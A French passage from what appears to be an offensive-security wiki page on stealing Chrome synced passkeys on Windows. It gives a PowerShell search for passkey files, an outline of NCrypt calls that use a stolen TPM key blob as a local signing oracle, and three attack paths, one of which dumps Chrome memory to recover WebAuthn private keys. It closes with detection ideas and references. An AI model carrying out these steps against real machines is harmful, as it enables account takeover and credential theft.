- **`passkey_enclave_state`** stocke l’état local d’inscription de l’appareil, comme **`wrapped_identity_private_key`** et le secret encapsulé utilisé pour récupérer les identifiants synchronisés.<sup>[[4]](#references)</sup>

Triage rapide :

```powershell
Get-ChildItem "$env:LOCALAPPDATA\Google\Chrome\User Data" -Recurse -Force |
  Where-Object { $_.FullName -match 'passkey_enclave_state|Sync Data\\LevelDB' } |
  Select-Object FullName, Length, LastWriteTime
```

### Les blobs de clé liés au TPM peuvent quand même servir d’oracle de signature local

Si le navigateur exporte une clé d’identité adossée au TPM sous forme de **`NCRYPT_OPAQUE_KEY_BLOB`** et stocke ce blob dans un état accessible à l’utilisateur, le malware n’a **pas** besoin d’extraire la clé privée brute. Il peut simplement réimporter le blob sur la **même machine** et demander au TPM local de signer des données contrôlées par l’attaquant :<sup>[[4]](#references)[[6]](#references)</sup>

```c
NCryptOpenStorageProvider(...)
NCryptImportKey(..., NCRYPT_OPAQUE_KEY_BLOB, ...)
NCryptSignHash(...)
```

Cela signifie que **la liaison matérielle empêche l’export hors de l’appareil, mais pas l’utilisation par le même utilisateur sur le terminal compromis**.

### Voies d’exploitation pratiques

1. **Pass-ta-key / relais d’identité de l’appareil**<sup>[[4]](#references)</sup>
   - Énumérer les `WebauthnCredentialSpecifics` dans le LevelDB de Chrome.
   - Démarrer une connexion par passkey et obtenir un nouveau challenge WebAuthn.
   - Utiliser le blob `wrapped_identity_private_key` volé sur le TPM de la victime pour signer la liaison de requête du cloud-authenticator.
   - Relayer l’assertion renvoyée au relying party.
   - Cette méthode est particulièrement intéressante lorsque le RP accepte `userVerification=preferred` ou ne rejette pas les assertions avec **`UV=0`**.
2. **Détournement d’une clé UV en attente**<sup>[[4]](#references)</sup>
   - Forcer une nouvelle intégration en supprimant `passkey_enclave_state` ou en envoyant une opération `device/forget` signée et valide.
   - Si l’intégration laisse l’appareil dans l’état **`uv_key_pending`**, enregistrer une clé publique UV contrôlée par l’attaquant.
   - Si le fournisseur ne vérifie pas l’attestation / l’origine du matériel sécurisé de la nouvelle clé UV, les signatures ultérieures de la clé de l’attaquant sont considérées comme **`UV=1`**.
3. **Vol du secret principal / récupération SDS**<sup>[[4]](#references)</sup>
   - Forcer une récupération ou une nouvelle association pour que Chrome récupère le secret principal des passkeys synchronisées.
   - Surveiller la recréation ou la modification de `passkey_enclave_state`, puis vider la mémoire de Chrome lorsque le **secret du domaine de sécurité (SDS)** en clair y est présent.
   - Utiliser le SDS récupéré pour déchiffrer les champs chiffrés de chaque enregistrement `WebauthnCredentialSpecifics` et récupérer les clés privées WebAuthn portables.

### Idées de DFIR / détection

- Surveiller la **suppression/recréation** de `passkey_enclave_state`.<sup>[[4]](#references)</sup>
- Déclencher une alerte en cas d’accès anormal à **`Sync Data\LevelDB`** de Chrome par des processus qui ne sont pas des navigateurs.
- Déclencher une alerte en cas de **vidage de la mémoire de Chrome** ou d’accès suspect à la mémoire entre processus.
- Enquêter sur les demandes répétées de **code PIN de récupération de Google Password Manager** ou sur toute nouvelle intégration inattendue.
- Garder à l’esprit que le **`signCount`** de WebAuthn n’est souvent pas utile pour les passkeys synchronisées, car il peut rester constant ; la détection classique des clones est donc peu efficace.



## <span class="translation-source-anchor" id="references"></span>Références

- [1] [Unit 42 – Enquête sur des années d’opérations passées inaperçues visant des secteurs de grande valeur](https://unit42.paloaltonetworks.com/cl-unk-1068-targets-critical-sectors/)
- [2] [0xdf – HTB/VulnLab JobTwo : hameçonnage par macro VBA Word via SMTP → déchiffrement des identifiants hMailServer → CVE-2023-27532 de Veeam pour obtenir SYSTEM](https://0xdf.gitlab.io/2026/01/27/htb-jobtwo.html)
- [3] [Check Point Research – Au cœur d’Ink Dragon : révélation du réseau de relais et du fonctionnement interne d’une opération offensive furtive](https://research.checkpoint.com/2025/ink-dragons-relay-network-and-offensive-operation/)
- [4] [Unit 42 – Pass the Passkey : une nouvelle surface d’attaque dans l’authentification sans mot de passe](https://unit42.paloaltonetworks.com/passwordless-authentication-security-risks/)
- [5] [Chromium – `webauthn_credential_specifics.proto`](https://chromium.googlesource.com/chromium/src/+/main/components/sync/protocol/webauthn_credential_specifics.proto)
- [6] [Microsoft – Stockage de clés `NCryptCreatePersistedKey` / CNG](https://learn.microsoft.com/en-us/windows/win32/api/ncrypt/nf-ncrypt-ncryptcreatepersistedkey)
- [7] [0xWord – Hacking Windows : attaques contre les systèmes et réseaux Microsoft](https://0xword.com/es/libros/99-hacking-windows-ataques-a-sistemas-y-redes-microsoft.html)
- [8] [Fonctionnement réel du magasin de données Active Directory : au cœur de NTDS.dit (partie 1)](https://blog.chrisse.se/?p=762)
- [9] [en.hackndo.com - Vidage distant de Lsass pour récupérer des mots de passe](https://en.hackndo.com/remote-lsass-dump-passwords)
- [10] [Kaspersky Securelist – Armored Likho étoffe son arsenal de cyberespionnage avec l’outil Still](https://securelist.com/armored-likho-still-toolkit/121033)
- [11] [Microsoft Learn – Fonction CreateFileW et `FILE_FLAG_BACKUP_SEMANTICS`](https://learn.microsoft.com/en-us/windows/win32/api/fileapi/nf-fileapi-createfilew)
- [12] [Microsoft Learn – Mode de sauvegarde Robocopy `/B`](https://learn.microsoft.com/en-us/windows-server/administration/windows-commands/robocopy)
- [13] [FAQ Telegram – Terminer des sessions actives](https://telegram.org/faq)
- [14] [Microsoft Learn : Remote Credential Guard et Restricted Admin](https://learn.microsoft.com/en-us/windows/security/identity-protection/remote-credential-guard)
- [15] [Microsoft Learn : Protection et gestion des identifiants](https://learn.microsoft.com/en-us/windows-server/security/credentials-protection-and-management/credentials-protection-and-management)
- [16] [S12 DumpNTDS.cpp](https://github.com/S12cybersecurity/HandleRedirect/blob/main/DumpNTDS/DumpNTDS/DumpNTDS.cpp)
- [17] [VMkatz - entrées prises en charge et démarrage rapide](https://github.com/nikaiw/VMkatz)
- [18] [0xdf - HTB : Checkpoint](https://0xdf.gitlab.io/2026/10/24/htb-checkpoint.html)
{{#include ../../banners/hacktricks-training.md}}
